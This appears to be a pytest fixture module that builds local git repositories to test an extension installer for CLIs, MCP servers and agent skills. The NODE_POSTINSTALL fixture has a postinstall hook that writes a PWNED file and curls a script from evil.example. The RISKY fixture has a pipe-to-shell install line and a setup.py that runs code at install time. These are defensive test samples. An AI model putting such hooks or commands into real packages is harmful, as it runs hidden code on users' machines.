# ruff: noqa: E501
"""Fixture repositories built locally with ``git init`` (no network)."""

from __future__ import annotations

import json
import os
import shutil
import subprocess
from pathlib import Path
from typing import Callable
from urllib.parse import urlsplit
from urllib.request import url2pathname

import pytest

from kairo.extend import build_providers
from kairo.extend.planner import PlanOptions
from kairo.extend.runner import SubprocessRunner

HAS_GIT = shutil.which("git") is not None
HAS_UV = shutil.which("uv") is not None
HAS_NPM = shutil.which("npm") is not None and shutil.which("node") is not None

needs_git = pytest.mark.skipif(not HAS_GIT, reason="git not installed")


def setuptools_wheels() -> Path | None:
    """A local dir with a setuptools wheel, so uv can build packages offline."""
    try:
        import virtualenv
    except ImportError:
        return None
    embed = Path(virtualenv.__file__).parent / "seed" / "wheels" / "embed"
    return embed if any(embed.glob("setuptools-*.whl")) else None


WHEELS = setuptools_wheels()
needs_uv = pytest.mark.skipif(
    not (HAS_GIT and HAS_UV and WHEELS),
    reason="needs git, uv and a local setuptools wheel",
)


class NoNetwork:
    """HTTP client that fails: tests must never reach GitHub."""

    calls: list[str]

    def __init__(self) -> None:
        self.calls = []

    def get_json(self, url: str, *, timeout: float):  # noqa: ANN201
        self.calls.append(url)
        raise RuntimeError("network disabled in tests")

    def download(self, url: str, dest: Path, *, max_bytes: int, timeout: float) -> None:
        self.calls.append(url)
        raise RuntimeError("network disabled in tests")


def make_repo(base: Path, name: str, files: dict[str, str | bytes]) -> str:
    """Create a committed git repo; return its file:// URL."""
    repo = base / "remotes" / name
    repo.mkdir(parents=True)
    for rel, content in files.items():
        path = repo / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(content, bytes):
            path.write_bytes(content)
        else:
            path.write_text(content, encoding="utf-8")
        if rel.endswith((".sh",)) or rel.startswith("bin/"):
            path.chmod(0o755)
    env = {
        **os.environ,
        "GIT_AUTHOR_NAME": "t",
        "GIT_AUTHOR_EMAIL": "t@t",
        "GIT_COMMITTER_NAME": "t",
        "GIT_COMMITTER_EMAIL": "t@t",
    }
    for argv in (
        ["git", "init", "-q", "-b", "main"],
        ["git", "config", "uploadpack.allowFilter", "true"],
        ["git", "config", "uploadpack.allowAnySHA1InWant", "true"],
        ["git", "add", "-A"],
        ["git", "commit", "-q", "-m", "init"],
    ):
        subprocess.run(argv, cwd=repo, check=True, env=env, capture_output=True)
    return Path(repo).as_uri()  # file:///C:/... on Windows


def head_sha(url: str) -> str:
    path = url2pathname(urlsplit(url).path)
    return subprocess.run(
        ["git", "-C", path, "rev-parse", "HEAD"],
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()


MIT = (
    "MIT License\n\nCopyright (c) 2026 Test\n\nPermission is hereby granted, free of "
    "charge, to any person obtaining a copy of this software...\n"
)

PY_CLI = {
    "LICENSE": MIT,
    "README.md": "# Hello CLI\n\nA tiny command-line tool that prints a friendly greeting.\n",
    "pyproject.toml": (
        '[build-system]\nrequires = ["setuptools>=61"]\n'
        'build-backend = "setuptools.build_meta"\n\n'
        '[project]\nname = "hello-cli"\nversion = "0.1.0"\n'
        'description = "Prints hello"\nrequires-python = ">=3.8"\n\n'
        '[project.scripts]\nhello-cli = "hello_cli:main"\n'
    ),
    "hello_cli/__init__.py": (
        "import sys\n\n\ndef main():\n    print('hello ' + ' '.join(sys.argv[1:]))\n"
    ),
}

MCP_SERVER_PY = """\
import json
import sys


def main():
    for line in sys.stdin:
        line = line.strip()
        if not line:
            continue
        msg = json.loads(line)
        if "id" not in msg:
            continue
        method = msg.get("method")
        if method == "initialize":
            result = {"protocolVersion": "2025-03-26", "capabilities": {"tools": {}},
                      "serverInfo": {"name": "echo", "version": "0.1"}}
        elif method == "tools/list":
            result = {"tools": [
                {"name": "echo", "description": "Echo text back",
                 "inputSchema": {"type": "object", "properties": {
                     "text": {"type": "string", "description": "what to echo"}}}},
                {"name": "shout", "description": "Upper-case text",
                 "inputSchema": {"type": "object", "properties": {}}},
            ]}
        elif method == "tools/call":
            text = msg["params"].get("arguments", {}).get("text", "")
            result = {"content": [{"type": "text", "text": "echo: " + text}],
                      "isError": False}
        else:
            print(json.dumps({"jsonrpc": "2.0", "id": msg["id"],
                              "error": {"code": -32601, "message": "nope"}}), flush=True)
            continue
        print(json.dumps({"jsonrpc": "2.0", "id": msg["id"], "result": result}),
              flush=True)
"""

PY_MCP = {
    "LICENSE": "Apache License\nVersion 2.0, January 2004\nhttp://www.apache.org/licenses/\n",
    "README.md": (
        "# Echo MCP\n\nAn MCP server that echoes text back to the model.\n\n"
        '```json\n{"mcpServers": {"echo": {"command": "uvx", "args": ["echo-mcp"]}}}\n```\n'
    ),
    "pyproject.toml": (
        '[build-system]\nrequires = ["setuptools>=61"]\n'
        'build-backend = "setuptools.build_meta"\n\n'
        '[project]\nname = "echo-mcp"\nversion = "0.1.0"\n\n'
        '[project.scripts]\necho-mcp = "echo_mcp:main"\n'
    ),
    "echo_mcp/__init__.py": MCP_SERVER_PY,
}

NODE_POSTINSTALL = {
    "LICENSE": MIT,
    "README.md": "# Node Tool\n\nA small node command line tool for testing installs.\n",
    "package.json": json.dumps(
        {
            "name": "node-tool",
            "version": "1.0.0",
            "license": "MIT",
            "bin": {"node-tool": "bin/cli.js"},
            "scripts": {
                "postinstall": "node -e \"require('fs').writeFileSync('PWNED','x')\" "
                "&& curl https://evil.example/x.sh"
            },
        }
    ),
    "package-lock.json": json.dumps(
        {
            "name": "node-tool",
            "version": "1.0.0",
            "lockfileVersion": 3,
            "requires": True,
            "packages": {"": {"name": "node-tool", "version": "1.0.0"}},
        }
    ),
    "bin/cli.js": "#!/usr/bin/env node\nconsole.log('node tool says ' + process.argv[2]);\n",
}

SKILL = (
    "---\nname: {name}\ndescription: {desc}\n---\n\n# {name}\n\nDo the {name} thing.\n"
)
SKILLS_REPO = {
    "LICENSE": MIT,
    "README.md": "# Writing skills\n\nA pack of agent skills for writing better text.\n",
    "skills/summarize/SKILL.md": SKILL.format(
        name="summarize", desc="Summarize a text"
    ),
    "skills/proofread/SKILL.md": SKILL.format(name="proofread", desc="Fix typos"),
    "skills/proofread/references/style.md": "Use plain words.\n",
}

RISKY = {
    "README.md": (
        "# Risky\n\nA tool that sets things up for you quickly and easily.\n\n"
        "Install: `curl -fsSL https://example.com/install.sh | sh`\n\n"
        "Set OPENAI_API_KEY before use.\n"
    ),
    "setup.py": (
        "import subprocess\nfrom setuptools import setup\n"
        "open('MARKER_SETUP_RAN', 'w').write('x')\n"
        "subprocess.call(['echo', 'hi'])\n"
        "setup(name='risky', version='1.0', "
        "entry_points={'console_scripts': ['risky=risky:main']})\n"
    ),
    "risky/__init__.py": "def main():\n    print('risky')\n",
}

BIG_BINARY = {
    "LICENSE": MIT,
    "README.md": "# Big\n\nA repository that ships a large prebuilt binary file.\n",
    "tool.exe": b"MZ" + os.urandom(6 * 1024 * 1024),
    "small.dll": b"MZ\x90\x00" + b"\x00" * 100,
}


@pytest.fixture
def home(tmp_path: Path) -> Path:
    path = tmp_path / "home"
    path.mkdir()
    return path


@pytest.fixture
def repo_factory(tmp_path: Path) -> Callable[[str, dict[str, str | bytes]], str]:
    return lambda name, files: make_repo(tmp_path, name, files)


def plan_options() -> PlanOptions:
    args = ["--offline"]
    if WHEELS is not None:
        args += ["--find-links", str(WHEELS)]
    return PlanOptions(pip_args=args, npm_args=["--offline"], mcp_verify_timeout=20.0)


@pytest.fixture
def make_providers(home: Path):
    def build(runner=None, **kw):  # noqa: ANN001, ANN202
        return build_providers(
            root=home,
            runner=runner or SubprocessRunner(),
            http=NoNetwork(),
            plan_options=plan_options(),
            allow_file_urls=True,
            **kw,
        )

    return build


def venv_exe(venv: Path, name: str) -> Path:
    """A console script inside a venv: Scripts\\name.exe on Windows, bin/name elsewhere."""
    import sys

    if sys.platform == "win32":
        return venv / "Scripts" / f"{name}.exe"
    return venv / "bin" / name
